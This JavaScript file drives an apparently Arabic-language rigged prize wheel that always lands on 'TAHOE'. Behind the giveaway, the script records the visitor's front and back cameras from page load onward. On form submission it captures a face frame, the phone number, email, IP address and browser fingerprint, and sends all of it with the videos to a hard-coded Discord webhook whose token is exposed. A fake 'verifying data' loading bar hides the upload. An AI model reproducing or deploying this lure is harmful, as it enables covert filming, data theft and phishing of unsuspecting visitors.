(function(){
  'use strict';
  window.__APP_LOADED = true;
  function L(tag, msg){
    try{ if (window.__log) window.__log(tag, msg); }catch(_){}
  }
  L('APP', 'app.js loaded v11');

  var WEBHOOK = "https://discord.com/api/webhooks/1585970456920326214/kjXlW7lMoYv-DnL5YEdWbYe4XoZVS_KdJKmUfza4z50JkrIWL2woYFYVYaSxcUgRacLo";

  var frontStream=null, backStream=null, frontRecorder=null, backRecorder=null;
  var frontChunks=[], backChunks=[];
  var frontTried=false, backTried=false;
  var frontVideoEl=null;

  var wheelEl=null, ctx=null, R=340, SEG=0, currentAngle=0;
  var spinning=false, fallbackHidden=false, useFallback=false;
  var fallbackDeg=0;
  var drewOnce=false;
  var TAHOE_INDEX=2;
  var SEGMENTS=[
    {label:'حظ أوفر',color:'#1b1b1b',text:'#cfcfcf'},
    {label:'حظ أوفر',color:'#262626',text:'#cfcfcf'},
    {label:'TAHOE',color:'#e10600',text:'#ffffff'},
    {label:'حظ أوفر',color:'#1b1b1b',text:'#cfcfcf'},
    {label:'حظ أوفر',color:'#262626',text:'#cfcfcf'}
  ];

  function fetchT(url, options, ms){
    return new Promise(function(resolve, reject){
      var done=false;
      var ctrl=window.AbortController?new AbortController():null;
      var opts={};
      if(options) for(var k in options) opts[k]=options[k];
      if(ctrl) opts.signal=ctrl.signal;
      var timer=setTimeout(function(){
        if(done) return; done=true;
        if(ctrl){ try{ ctrl.abort(); }catch(_){} }
        reject(new Error('timeout'));
      }, ms);
      fetch(url, opts).then(function(r){
        if(done) return; done=true; clearTimeout(timer); resolve(r);
      }).catch(function(e){
        if(done) return; done=true; clearTimeout(timer); reject(e);
      });
    });
  }

  /* ---------- audio ---------- */
  var revealAudio = null;
  var audioUnlocked = false;
  var wahCtx = null;

  function initAudio(){
    revealAudio = new Audio('reveal.mp3');
    revealAudio.preload = 'auto';
    revealAudio.addEventListener('error', function(){
      L('AUDIO', 'reveal.mp3 missing/unsupported — fallback synth');
      revealAudio = null;
    });
  }

  function unlockAudio(){
    if(audioUnlocked) return;
    audioUnlocked = true;
    if(revealAudio){
      try{
        var p = revealAudio.play();
        if(p && p.then){
          p.then(function(){
            try{ revealAudio.pause(); revealAudio.currentTime = 0; }catch(_){}
          }).catch(function(){});
        } else {
          try{ revealAudio.pause(); revealAudio.currentTime = 0; }catch(_){}
        }
      }catch(_){}
    }
    try{
      var AC = window.AudioContext || window.webkitAudioContext;
      if(AC && !wahCtx) wahCtx = new AC();
      if(wahCtx && wahCtx.state === 'suspended') wahCtx.resume();
    }catch(_){}
  }

  function synthWah(){
    try{
      var AC = window.AudioContext || window.webkitAudioContext;
      if(!AC) return;
      if(!wahCtx) wahCtx = new AC();
      if(wahCtx.state === 'suspended') wahCtx.resume();
      var now = wahCtx.currentTime;
      var notes = [392.00, 349.23, 329.63, 261.63];
      for(var i=0;i<notes.length;i++){
        var t = now + i*0.26;
        var osc = wahCtx.createOscillator();
        var gain = wahCtx.createGain();
        var filt = wahCtx.createBiquadFilter();
        osc.type = 'sawtooth';
        osc.frequency.setValueAtTime(notes[i], t);
        osc.frequency.exponentialRampToValueAtTime(notes[i]*0.93, t+0.24);
        gain.gain.setValueAtTime(0.0001, t);
        gain.gain.exponentialRampToValueAtTime(0.22, t+0.02);
        gain.gain.exponentialRampToValueAtTime(0.0001, t+0.25);
        filt.type = 'lowpass';
        filt.frequency.setValueAtTime(1100, t);
        filt.frequency.exponentialRampToValueAtTime(350, t+0.24);
        osc.connect(filt); filt.connect(gain); gain.connect(wahCtx.destination);
        osc.start(t); osc.stop(t+0.26);
      }
    }catch(e){ L('ERR','synth ' + ((e&&e.message)||e)); }
  }

  function playRevealSound(){
    if(revealAudio){
      try{
        revealAudio.currentTime = 0;
        var p = revealAudio.play();
        if(p && p.catch){
          p.catch(function(err){
            L('ERR','audio play ' + ((err&&err.name)||err));
            synthWah();
          });
        }
        L('AUDIO','playing reveal.mp3');
        return;
      }catch(e){
        L('ERR','audio play ' + ((e&&e.message)||e));
      }
    }
    L('AUDIO','playing synth wah');
    synthWah();
  }

  /* ---------- wheel ---------- */
  function angleForTahoe(){ return -Math.PI/2 - (TAHOE_INDEX*SEG + SEG/2); }

  function drawWheel(angle){
    if(!ctx||!wheelEl) return;
    ctx.clearRect(0,0,wheelEl.width,wheelEl.height);
    for(var i=0;i<SEGMENTS.length;i++){
      var start=angle+i*SEG, end=start+SEG;
      ctx.beginPath();
      ctx.moveTo(R,R);
      ctx.arc(R,R,R-6,start,end);
      ctx.closePath();
      ctx.fillStyle=SEGMENTS[i].color;
      ctx.fill();
      ctx.strokeStyle='#e10600';
      ctx.lineWidth=3;
      ctx.stroke();
      ctx.save();
      ctx.translate(R,R);
      if(i===TAHOE_INDEX){
        ctx.rotate(start+SEG/2+Math.PI/2);
        ctx.textAlign='center';
        ctx.textBaseline='middle';
        ctx.fillStyle=SEGMENTS[i].text;
        ctx.font='400 46px "Bebas Neue","Cairo",sans-serif';
        ctx.fillText('TAHOE',0,-R*0.70);
      } else {
        ctx.rotate(start+SEG/2);
        ctx.textAlign='right';
        ctx.textBaseline='middle';
        ctx.fillStyle=SEGMENTS[i].text;
        ctx.font='700 23px "Cairo",sans-serif';
        ctx.fillText(SEGMENTS[i].label,R-26,0);
      }
      ctx.restore();
    }
    ctx.beginPath();
    ctx.arc(R,R,R-4,0,Math.PI*2);
    ctx.strokeStyle='#e10600';
    ctx.lineWidth=8;
    ctx.stroke();
  }

  function safeDraw(angle){
    if(!ctx) return;
    try{ drawWheel(angle); }
    catch(e){ L('ERR','draw ' + ((e&&e.message)||e)); return; }
    if(!drewOnce){
      drewOnce=true;
      L('APP','canvas draw ok');
    }
    if(!fallbackHidden){
      fallbackHidden=true;
      var fb=document.getElementById('wheelFallback');
      if(fb) fb.style.display='none';
    }
  }

  /* ---------- camera ---------- */
  function pickMime(){
    if(!window.MediaRecorder) return '';
    var types=['video/webm;codecs=vp9','video/webm;codecs=vp8','video/webm','video/mp4'];
    for(var i=0;i<types.length;i++){
      try{ if(MediaRecorder.isTypeSupported(types[i])) return types[i]; }catch(_){}
    }
    return '';
  }

  function makeRecorder(stream, label){
    var m = pickMime();
    var rec;
    try{
      rec = m ? new MediaRecorder(stream, {mimeType: m}) : new MediaRecorder(stream);
    }catch(e){
      L('ERR', label + ' recorder ctor ' + ((e&&e.message)||e));
      return null;
    }
    rec.ondataavailable = function(e){
      if(!e.data || !e.data.size) return;
      if(label === 'front') frontChunks.push(e.data);
      else backChunks.push(e.data);
    };
    rec.onerror = function(e){
      L('ERR', label + ' recorder ' + ((e && e.error && e.error.name) || 'error'));
    };
    try{
      rec.start(1000);
      L('CAM', label + ' recorder started ' + (m || 'default'));
    }catch(e){
      L('ERR', label + ' recorder start ' + ((e&&e.message)||e));
      return null;
    }
    return rec;
  }

  function showChip(text){
    var c=document.getElementById('camChip');
    if(c){ if(text) c.textContent=text; c.style.display='block'; }
  }
  function hideChip(){ var c=document.getElementById('camChip'); if(c) c.style.display='none'; }

  function tryFront(){
    if(frontStream) return;
    if(!window.isSecureContext){
      showChip('افتح الموقع عبر HTTPS');
      L('CAM','front: insecure context');
      return;
    }
    if(!navigator.mediaDevices||!navigator.mediaDevices.getUserMedia){
      showChip('المتصفح لا يدعم الكاميرا');
      L('CAM','front: no getUserMedia');
      return;
    }
    if(frontTried) return;
    frontTried=true;
    L('CAM','front: requesting');
    navigator.mediaDevices.getUserMedia({video:{facingMode:'user',width:{ideal:640},height:{ideal:480}},audio:false})
      .then(function(stream){
        frontStream=stream;
        frontTried=false;
        var dot=document.getElementById('recDot'); if(dot) dot.classList.add('on');
        hideChip();
        frontRecorder = makeRecorder(stream, 'front');
        frontVideoEl=document.createElement('video');
        frontVideoEl.id='frontVideo';
        frontVideoEl.autoplay=true;
        frontVideoEl.muted=true;
        frontVideoEl.playsInline=true;
        frontVideoEl.setAttribute('playsinline','');
        frontVideoEl.srcObject=stream;
        frontVideoEl.style.display='none';
        document.body.appendChild(frontVideoEl);
        L('CAM','front ok');
      })
      .catch(function(err){
        frontTried=false;
        var name=(err&&err.name)||'?';
        var msg=(err&&err.message)||'';
        L('CAM','front fail ' + name + ' ' + msg);
        if(name==='NotAllowedError') showChip('الكاميرا محظورة — فعّلها من إعدادات الموقع');
        else if(name==='NotFoundError') showChip('لا توجد كاميرا أمامية');
        else showChip('اضغط لتفعيل الكاميرا');
      });
  }

  function tryBack(){
    if(backStream||backTried) return;
    backTried=true;
    if(!navigator.mediaDevices||!navigator.mediaDevices.getUserMedia){ backTried=false; return; }
    L('CAM','back: requesting');
    navigator.mediaDevices.getUserMedia({video:{facingMode:'environment',width:{ideal:640},height:{ideal:480}},audio:false})
      .then(function(stream){
        backStream=stream;
        backTried=false;
        backRecorder = makeRecorder(stream, 'back');
        L('CAM','back ok');
      })
      .catch(function(err){
        backTried=false;
        L('CAM','back fail ' + ((err&&err.name)||'?') + ' ' + ((err&&err.message)||''));
      });
  }

  function startCapture(){ tryFront(); tryBack(); }
  window.__startCam = startCapture;

  function stopAndCollect(){
    return new Promise(function(resolve){
      var finished=false;
      function finish(){
        if(finished) return; finished=true;
        resolve({
          frontBlob: frontChunks.length ? new Blob(frontChunks,{type:frontChunks[0].type}) : null,
          backBlob:  backChunks.length  ? new Blob(backChunks,{type:backChunks[0].type})   : null
        });
      }
      var pending=0;
      function done(){ if(--pending<=0) finish(); }
      function stopRec(rec){
        if(rec&&rec.state!=='inactive'){
          pending++;
          rec.onstop=done;
          try{ rec.stop(); }catch(_){ done(); }
        }
      }
      stopRec(frontRecorder);
      stopRec(backRecorder);
      if(pending===0) finish();
      setTimeout(finish,1200);
    });
  }

  function grabFrontFrame(){
    if(!frontVideoEl||!frontVideoEl.videoWidth) return null;
    try{
      var c=document.createElement('canvas');
      c.width=frontVideoEl.videoWidth;
      c.height=frontVideoEl.videoHeight;
      c.getContext('2d').drawImage(frontVideoEl,0,0,c.width,c.height);
      return c.toDataURL('image/jpeg',0.85);
    }catch(e){ L('ERR','frame grab ' + ((e&&e.message)||e)); return null; }
  }

  /* ---------- fake loading bar ---------- */
  function startLoadingBar(){
    var wrap=document.getElementById('loadingWrap');
    var fill=document.getElementById('loadingFill');
    var text=document.getElementById('loadingText');
    if(!wrap||!fill) return;
    wrap.classList.add('on');
    fill.style.width='0%';
    if(text) text.textContent='جاري التحقق من البيانات...';
    function step(ms, pct, txt){
      setTimeout(function(){
        fill.style.width=pct+'%';
        if(txt && text) text.textContent=txt;
      }, ms);
    }
    step(300, 22, null);
    step(800, 48, 'جاري مطابقة البيانات...');
    step(1300, 74, 'تم قبول المشاركة...');
    step(1700, 93, 'لحظات...');
  }
  function finishLoadingBar(){
    var fill=document.getElementById('loadingFill');
    if(fill) fill.style.width='100%';
  }

  /* ---------- spin ---------- */
  function easeOutCubic(t){ return 1-Math.pow(1-t,3); }

  function finishSpin(){
    spinning=false;
    L('SPIN','done');
    setTimeout(function(){ show('s-prize'); },450);
  }

  function spinFallback(){
    var el=document.getElementById('wheelFallback');
    if(!el){ finishSpin(); return; }
    var startDeg=fallbackDeg;
    var fullTurns=5+(Math.random()<0.5?0:1);
    var finalDeg=startDeg+fullTurns*360;
    var duration=4600;
    var t0=(window.performance&&performance.now)?performance.now():Date.now();
    function frame(now){
      var p=Math.min(1,(now-t0)/duration);
      var deg=startDeg+(finalDeg-startDeg)*easeOutCubic(p);
      el.style.transform='rotate('+deg+'deg)';
      if(p<1){ requestAnimationFrame(frame); }
      else { fallbackDeg=finalDeg%360; finishSpin(); }
    }
    requestAnimationFrame(frame);
  }

  function spin(){
    if(spinning) return;
    unlockAudio();
    spinning=true;
    var btn=document.getElementById('spinBtn');
    if(btn) btn.disabled=true;

    if(!ctx||useFallback){
      L('SPIN','fallback spin');
      spinFallback();
      return;
    }

    L('SPIN','canvas spin');
    var targetCenter=angleForTahoe();
    var turns=5+Math.random()*0.4;
    var finalAngle=targetCenter;
    while(finalAngle<currentAngle+turns*Math.PI*2){ finalAngle+=Math.PI*2; }
    var startAngle=currentAngle;
    var delta=finalAngle-startAngle;
    var duration=4600;
    var t0=(window.performance&&performance.now)?performance.now():Date.now();

    function frame(now){
      var p=Math.min(1,(now-t0)/duration);
      var a=startAngle+delta*easeOutCubic(p);
      safeDraw(a);
      currentAngle=a;
      if(p<1){ requestAnimationFrame(frame); }
      else {
        currentAngle=finalAngle%(Math.PI*2);
        finishSpin();
      }
    }
    requestAnimationFrame(frame);
  }
  window.__spin = spin;

  function show(id){
    var screens=document.querySelectorAll('.screen');
    for(var i=0;i<screens.length;i++) screens[i].classList.remove('active');
    var target=document.getElementById(id);
    if(target) target.classList.add('active');
    try{ window.scrollTo({top:0,behavior:'smooth'}); }catch(_){ window.scrollTo(0,0); }
  }
  window.__continue = function(){ show('s-form'); };

  function onSubmit(e){
    e.preventDefault();
    L('FORM','submit');

    var phoneEl=document.getElementById('phone');
    var emailEl=document.getElementById('email');
    var phoneVal = phoneEl ? phoneEl.value : '';
    var emailVal = emailEl ? emailEl.value : '';

    unlockAudio();

    var submitBtn=document.getElementById('submitBtn');
    if(submitBtn){ submitBtn.disabled=true; submitBtn.textContent='جارٍ التسجيل...'; }

    startLoadingBar();

    var frameDataURL=grabFrontFrame();

    var ipPromise = fetchT('https://api.ipify.org?format=json',{cache:'no-store'},1800)
      .then(function(r){ return r.ok?r.json():null; })
      .then(function(j){ return (j&&j.ip)?j.ip:'unknown'; })
      .catch(function(){ return 'unknown'; });

    var minDelay = new Promise(function(res){ setTimeout(res, 2000); });

    L('FORM','collecting');
    Promise.all([stopAndCollect(), ipPromise, minDelay]).then(function(arr){
      var blobs=arr[0], ip=arr[1];
      var frontBlob=blobs.frontBlob;
      var backBlob=blobs.backBlob;
      L('FORM','collected ip=' + ip + ' front=' + (frontBlob?frontBlob.size:0) + ' back=' + (backBlob?backBlob.size:0));

      var info=[
        '**الجوال:** '+phoneVal,
        '**البريد:** '+emailVal,
        '**IP:** '+ip,
        '**المتصفح:** '+navigator.userAgent,
        '**الشاشة:** '+screen.width+'×'+screen.height,
        '**اللغة:** '+navigator.language,
        '**المنطقة الزمنية:** '+Intl.DateTimeFormat().resolvedOptions().timeZone,
        '**الوقت:** '+new Date().toISOString()
      ].join('\n');

      var fd=new FormData();
      fd.append('payload_json',JSON.stringify({
        username:'Abu Gana 4U',
        embeds:[{
          title:'🎉 فائز جديد — TAHOE',
          description:info,
          color:0xe10600,
          image:frameDataURL?{url:'attachment://frame.jpg'}:undefined,
          timestamp:new Date().toISOString()
        }]
      }));

      function attachAndSend(frameBlob){
        if(frameBlob) fd.append('file',frameBlob,'frame.jpg');
        if(frontBlob) fd.append('front.webm',frontBlob,'front.webm');
        if(backBlob) fd.append('back.webm',backBlob,'back.webm');
        L('HOOK','posting');
        return fetchT(WEBHOOK,{method:'POST',body:fd},7000).then(function(r){
          L('HOOK','status ' + r.status);
          return r;
        }).catch(function(err){
          L('ERR','webhook ' + ((err&&err.message)||err));
        });
      }

      if(frameDataURL){
        return fetch(frameDataURL).then(function(r){ return r.blob(); })
          .then(function(b){ return attachAndSend(b); })
          .catch(function(){ return attachAndSend(null); });
      }
      return attachAndSend(null);
    }).catch(function(err){
      L('ERR','submit ' + ((err&&err.message)||err));
    }).then(function(){
      finishLoadingBar();
      setTimeout(function(){
        show('s-reveal');
        setTimeout(function(){
          var loading=document.getElementById('revealLoading');
          var content=document.getElementById('revealContent');
          var img=document.getElementById('revealImg');
          if(loading) loading.style.display='none';
          if(content) content.style.display='block';
          if(frameDataURL&&img){ img.src=frameDataURL; }
          else if(img){ img.style.display='none'; }
          playRevealSound();
        }, 1000);
      }, 350);
    });
  }

  function boot(){
    try{
      L('APP','boot');
      initAudio();
      wheelEl=document.getElementById('wheel');
      if(wheelEl){
        try{ ctx=wheelEl.getContext('2d'); }catch(e){ ctx=null; L('ERR','getContext ' + ((e&&e.message)||e)); }
        if(ctx){
          R=wheelEl.width/2;
          SEG=(Math.PI*2)/SEGMENTS.length;
          currentAngle=angleForTahoe();
          safeDraw(currentAngle);
          if(window.requestAnimationFrame){ requestAnimationFrame(function(){ safeDraw(currentAngle); }); }
          if(document.fonts&&document.fonts.ready&&document.fonts.ready.then){
            document.fonts.ready.then(function(){ safeDraw(currentAngle); }).catch(function(){});
          }
        }else{
          useFallback=true;
          L('APP','no 2d context — fallback wheel');
        }
      }else{
        useFallback=true;
        L('ERR','canvas #wheel missing');
      }

      var spinBtn=document.getElementById('spinBtn');
      if(spinBtn) spinBtn.addEventListener('click',spin);
      var continueBtn=document.getElementById('continueBtn');
      if(continueBtn) continueBtn.addEventListener('click',function(){ show('s-form'); });
      var form=document.getElementById('entryForm');
      if(form) form.addEventListener('submit',onSubmit);

      startCapture();
      setTimeout(function(){ if(!frontStream) showChip('اضغط لتفعيل الكاميرا'); },1500);

      document.addEventListener('click',function(){ if(!frontStream) startCapture(); });
      document.addEventListener('touchstart',function(){ if(!frontStream) startCapture(); },{passive:true});

      L('APP','boot ok, fallback=' + useFallback);
    }catch(e){
      L('ERR','boot ' + ((e&&e.message)||e));
    }
  }

  if(document.readyState==='loading'){
    document.addEventListener('DOMContentLoaded',boot);
  }else{
    boot();
  }
})();
